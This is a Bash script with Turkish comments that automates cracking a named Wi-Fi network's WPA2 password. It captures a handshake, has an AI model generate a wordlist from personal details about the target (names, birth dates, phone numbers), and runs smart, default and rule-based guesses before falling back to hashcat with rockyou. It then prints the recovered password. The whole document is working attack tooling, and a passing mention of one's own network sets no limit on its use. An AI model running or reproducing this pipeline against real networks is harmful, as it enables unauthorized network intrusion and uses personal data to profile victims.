#!/bin/bash
# aisaldir — AI OTOPILOT: bir SSID'yi uctan uca, AKILLI sekilde kir.
#   tara+yakala -> AI wordlist uret -> akilli/default + AI-liste + rockyou (hashcat) -> sifre + rapor
# Kullanim: aisaldir.sh "SSID" ["ek ipuclari: isim,dogum,telefon"] [capture_sn]
SSID="$1"; HINTS="${2:-$1}"; SECS="${3:-25}"
DIR="$(cd "$(dirname "$0")" && pwd)"
PY="${HN_PY:-python3}"
[ -z "$SSID" ] && { echo 'Kullanim: aisaldir.sh "SSID" ["isim,dogum,telefon"]'; exit 1; }
grab(){ grep -oE "BULUNDU: '[^']+'" | sed "s/.*'\(.*\)'/\1/" | head -1; }

echo "════════ AI SALDIRI // $SSID ════════"
echo ">> [1/4] Handshake yakalaniyor (cift bant). Kendi aginsa hedef cihazi KAPAT-AC."
bash "$DIR/mac_handshake.sh" "$SSID" "$SECS" 2>&1 | grep -vE '^\s*$' | tail -8
[ -s /tmp/hs_last.pcap ] || { echo ">> [X] Handshake yok (dahili kart deauth atamaz; cihaz baglanmali / Linux kutusu+adaptor)."; exit 2; }

echo ">> [2/4] AI hedefe-ozel wordlist uretiliyor (ogg-qwen)..."
AIW=$("$PY" "$DIR/aiwordlist.py" "$HINTS" 300 2>/dev/null | grep -oE '/[^ ]+\.txt' | head -1)
echo "   AI wordlist: ${AIW:-<uretilemedi>}"

echo ">> [3/4] Kiriliyor: akilli aday + BSSID-default + AI wordlist (wpacrack: FT+standart)..."
PW=$("$PY" "$DIR/wpacrack.py" /tmp/hs_last.pcap "${AIW:--}" "$SSID" --smart --defaults --rules 2>/dev/null | grab)
if [ -z "$PW" ] && [ -s "$HOME/rockyou.txt" ]; then
  echo "   bulunamadi -> rockyou (hashcat GPU, standart WPA2)..."
  PW=$(bash "$DIR/hccrack.sh" /tmp/hs_last.pcap "$HOME/rockyou.txt" 2>/dev/null | grab)
fi

echo ">> [4/4] SONUC:"
if [ -n "$PW" ]; then
  echo "╔══════════════════════════════════════╗"
  printf "║  %-36s║\n" "$SSID"
  printf "║  SIFRE: %-30s║\n" "$PW"
  echo "╚══════════════════════════════════════╝"
else
  echo "   Bulunamadi (akilli+AI+rockyou). Daha cok ipucu ver (isim/dogum/telefon) ya da mask dene."
fi
